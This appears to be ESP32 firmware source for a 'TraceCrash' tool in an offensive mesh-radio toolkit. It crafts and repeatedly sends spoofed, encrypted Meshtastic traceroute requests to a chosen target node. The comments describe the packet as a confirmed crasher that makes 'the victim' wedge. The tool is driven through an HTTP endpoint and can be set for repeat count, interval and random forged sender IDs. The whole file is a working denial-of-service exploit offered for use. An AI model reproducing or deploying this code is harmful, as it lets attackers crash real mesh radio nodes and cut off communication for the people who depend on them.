#include "trkill.h"

#include <Arduino.h>
#include <esp_random.h>
#include <string.h>

#include <pb_decode.h>
#include <pb_encode.h>

#include "api.h"
#include "control.h"
#include "config.h"
#include "frame.h"
#include "hackmesh.pb.h"
#include "hm_log.h"
#include "meshcrypto.h"

namespace hm {

// Meshtastic PacketHeader — fixed 16-byte layout (little-endian on ESP32).
struct __attribute__((packed)) MeshHeader {
  uint32_t to;
  uint32_t from;
  uint32_t id;
  uint8_t flags;
  uint8_t channel;
  uint8_t next_hop;
  uint8_t relay_node;
};
static_assert(sizeof(MeshHeader) == 16, "header must be 16 bytes");

static TraceCrash *s_inst = nullptr;

void TraceCrash::begin(PacketBus &bus, Api &api) {
  bus_ = &bus;
  s_inst = this;

  // CONTROL/END stops us, like the other repeating tools.
  bus.subscribe([this](const Frame &f) {
    if (f.kind == Frame::CONTROL && f.level == CTRL_END) {
      active_ = false;
      logf("trkill: stopped by CONTROL/END");
    }
  });

  api.post("/api/tools/trkill", [](Req &req, Res &res) {
    controlPostBody(CMD_TRACECRASH, (const uint8_t *)req.body().c_str(), req.body().length());
    res.status(202, "queued");
  });
}

void TraceCrash::applyCmd(const uint8_t *data, size_t len) {
  hackmesh_TraceCrash cmd = hackmesh_TraceCrash_init_zero;
  pb_istream_t is = pb_istream_from_buffer(data, len);
  if (!pb_decode(&is, hackmesh_TraceCrash_fields, &cmd)) {
    logf("trkill: bad protobuf");
    return;
  }
  if (cmd.stop) {
    active_ = false;
    logf("trkill: stop");
    return;
  }
  if (!cmd.target) {  // no victim => nothing to aim at
    logf("trkill: no target");
    return;
  }
  target_ = cmd.target;
  baseFrom_ = cmd.from;
  randomFrom_ = (cmd.from == 0);
  channel_ = cmd.channel ? (uint8_t)cmd.channel : 0x08;
  keyLen_ = cmd.key.size > sizeof(key_) ? sizeof(key_) : cmd.key.size;
  memcpy(key_, cmd.key.bytes, keyLen_);
  count_ = cmd.count;
  interval_ = cmd.interval_ms ? (int)cmd.interval_ms : 500;
  active_ = true;
  last_ = 0;  // fire on the next tick
  logf("trkill: start target=0x%08x from=%s ch=0x%02x count=%d interval=%d", target_,
       randomFrom_ ? "random" : "pinned", channel_, count_, interval_);
}

void TraceCrash::tick() {
  if (!active_ || !bus_) return;
  uint32_t now = millis();
  if (now - last_ < (uint32_t)interval_) return;
  last_ = now;
  // An unknown source is the whole point (the victim can't route the reply back
  // and wedges). Random high-bit id => never 0, never a node it knows.
  uint32_t from = randomFrom_ ? (esp_random() | 0x80000000u) : baseFrom_;
  fireOne(from);
  if (count_ > 0 && --count_ == 0) active_ = false;
}

void TraceCrash::fireOne(uint32_t from) {
  // 1) The minimal traceroute REQUEST, byte-for-byte the confirmed crasher:
  //    Data{portnum=TRACEROUTE_APP(70), want_response=true} with NO inner
  //    RouteDiscovery payload and NO bitfield -> encodes to `08 46 18 01`.
  hackmesh_MeshData d = hackmesh_MeshData_init_zero;
  d.portnum = 70;          // TRACEROUTE_APP
  d.want_response = true;  // makes the victim build+send a reply
  // d.payload stays empty -> empty RouteDiscovery (the "pre-hop firmware" shape)
  uint8_t dataBuf[16];
  pb_ostream_t dos = pb_ostream_from_buffer(dataBuf, sizeof(dataBuf));
  if (!pb_encode(&dos, hackmesh_MeshData_fields, &d)) return;

  // 2) encrypt with the channel key (default if none supplied). Nonce = id+from.
  uint32_t pid = esp_random();
  uint8_t key[32];
  size_t klen = meshExpandKey(key_, keyLen_, key);
  if (!klen) {
    memcpy(key, meshDefaultKey(), 16);
    klen = 16;
  }
  uint8_t enc[16];
  meshCrypt(key, klen, pid, from, dataBuf, enc, dos.bytes_written);

  // 3) prepend the 16-byte header. hop_start == hop_limit (getHopsAway == 0 on
  //    the victim, so it never inserts unknown hops), want_ack=0, next_hop/
  //    relay_node zeroed — exactly the captured packet.
  MeshHeader h;
  h.to = target_;
  h.from = from;
  h.id = pid;
  h.flags = (config.hop & 0x07) | ((config.hop & 0x07) << 5);
  h.channel = channel_;
  h.next_hop = 0;
  h.relay_node = 0;

  uint8_t pkt[sizeof(MeshHeader) + 16];
  memcpy(pkt, &h, sizeof(h));
  memcpy(pkt + sizeof(h), enc, dos.bytes_written);

  Frame f;
  f.dir = Frame::TX;
  f.timestampMs = millis();
  f.payload = pkt;
  f.len = sizeof(h) + dos.bytes_written;
  bus_->publish(f);
}

bool traceCrashRunning() { return s_inst && s_inst->running(); }

}  // namespace hm
